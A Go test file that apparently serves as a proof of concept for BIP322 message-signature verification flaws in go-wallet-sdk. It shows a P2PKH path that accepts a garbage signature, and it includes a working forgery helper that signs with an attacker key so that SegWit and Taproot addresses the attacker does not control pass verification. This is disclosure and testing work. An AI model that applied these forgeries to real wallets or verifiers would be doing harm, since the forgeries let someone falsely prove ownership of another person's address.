package bitcoin

import (
	"bytes"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"testing"

	"github.com/btcsuite/btcd/btcec/v2/ecdsa"
	"github.com/btcsuite/btcd/btcec/v2/schnorr"
	"github.com/btcsuite/btcd/btcutil"
	"github.com/btcsuite/btcd/chaincfg"
	"github.com/btcsuite/btcd/txscript"
	"github.com/btcsuite/btcd/wire"
)

func runCase(name string, fn func() error) (err error) {
	defer func() {
		if r := recover(); r != nil {
			fmt.Printf("%s PANIC %v\n", name, r)
			err = fmt.Errorf("panic: %v", r)
		}
	}()
	err = fn()
	fmt.Printf("%s err=%v\n", name, err)
	return err
}

func encodeWitness(items [][]byte) string {
	var buf bytes.Buffer
	_ = wire.WriteVarInt(&buf, 0, uint64(len(items)))
	for _, item := range items {
		_ = wire.WriteVarBytes(&buf, 0, item)
	}
	return base64.StdEncoding.EncodeToString(buf.Bytes())
}

// forgeWithAttackerKey builds a BIP322 witness for victimAddr signed only
// with the attacker's key. The sighash comes from the SDK's own public
// MPCUnsignedBip0322 helper (all inputs are public).
func forgeWithAttackerKey(msg, victimAddr, attackerWIF, attackerPub string, taproot bool) (string, error) {
	unsigned, err := MPCUnsignedBip0322(msg, victimAddr, attackerPub, &chaincfg.MainNetParams)
	if err != nil {
		return "", err
	}
	signHash, err := hex.DecodeString(unsigned.SignHashList[0])
	if err != nil {
		return "", err
	}
	wif, err := btcutil.DecodeWIF(attackerWIF)
	if err != nil {
		return "", err
	}
	if taproot {
		tweaked := txscript.TweakTaprootPrivKey(*wif.PrivKey, nil)
		sig, err := schnorr.Sign(tweaked, signHash)
		if err != nil {
			return "", err
		}
		return encodeWitness([][]byte{sig.Serialize()}), nil
	}
	sig := ecdsa.Sign(wif.PrivKey, signHash)
	attackerPubBytes, err := hex.DecodeString(attackerPub)
	if err != nil {
		return "", err
	}
	return encodeWitness([][]byte{
		append(sig.Serialize(), byte(txscript.SigHashAll)),
		attackerPubBytes,
	}), nil
}

// PoC for go-wallet-sdk BIP322 verification flaws.
// All keys/addresses below are the repository's own test vectors.
// No real funds or real private keys are used.
func TestPoCBip322Verification(t *testing.T) {
	msg := "Hello World"
	legacyAddr := "1LrCJN5FVSNinDvqYtRHeEVnf6Dt5e8HUz"
	legacyPub := "024f1bd355a61ec33cabdb7251f050fcbd922bbd0fae48743fe925b0b324493c77"
	segwitAddr := "bc1q9vza2e8x573nczrlzms0wvx3gsqjx7vavgkx0l"
	taprootAddr := "bc1ppv609nr0vr25u07u95waq5lucwfm6tde4nydujnu8npg4q75mr5sxq8lt3"
	victimPub := "02c7f12003196442943d8588e01aee840423cc54fc1521526a3b85c2b0cbd58872"
	attackerWIF := "cPnvkvUYyHcSSS26iD1dkrJdV7k1RoUqJLhn3CYxpo398PdLVE22"
	attackerPub, err := Wif2PubKeyHex(attackerWIF)
	if err != nil {
		t.Fatalf("attacker pubkey: %v", err)
	}
	fmt.Printf("attackerPub=%s\nvictimPub=%s\n", attackerPub, victimPub)

	err = runCase("CASE1 p2pkh garbage-sig", func() error {
		return VerifyMessage("AAAA", "", msg, legacyPub, legacyAddr, "bip322", &chaincfg.MainNetParams)
	})
	if err != nil {
		t.Errorf("case1: expected nil (unconditional pass), got %v", err)
	}

	err = runCase("CASE1b p2pkh garbage-sig attacker-pub", func() error {
		return VerifyMessage("AAAA", "", msg, attackerPub, legacyAddr, "bip322", &chaincfg.MainNetParams)
	})
	if err != nil {
		t.Errorf("case1b: expected nil, got %v", err)
	}

	err = runCase("CASE2 segwit garbage-sig", func() error {
		return VerifyMessage("AAAA", "", msg, victimPub, segwitAddr, "bip322", &chaincfg.MainNetParams)
	})
	if err == nil {
		t.Errorf("case2 control: expected error/panic, got nil")
	}

	err = runCase("CASE3 taproot garbage-sig", func() error {
		return VerifyMessage("AAAA", "", msg, victimPub, taprootAddr, "bip322", &chaincfg.MainNetParams)
	})
	if err == nil {
		t.Errorf("case3 control: expected error/panic, got nil")
	}

	sig, err := forgeWithAttackerKey(msg, segwitAddr, attackerWIF, attackerPub, false)
	if err != nil {
		t.Fatalf("case4 forge: %v", err)
	}
	err = runCase("CASE4 segwit attacker-key victim-addr", func() error {
		return VerifySimpleForBip0322(msg, segwitAddr, sig, attackerPub, &chaincfg.MainNetParams)
	})
	if err != nil {
		t.Errorf("case4: expected nil (missing pubkey/address binding), got %v", err)
	}

	sig, err = forgeWithAttackerKey(msg, taprootAddr, attackerWIF, attackerPub, true)
	if err != nil {
		t.Fatalf("case5 forge: %v", err)
	}
	err = runCase("CASE5 taproot attacker-key victim-addr", func() error {
		return VerifySimpleForBip0322(msg, taprootAddr, sig, attackerPub, &chaincfg.MainNetParams)
	})
	if err != nil {
		t.Errorf("case5: expected nil (missing pubkey/address binding), got %v", err)
	}
}
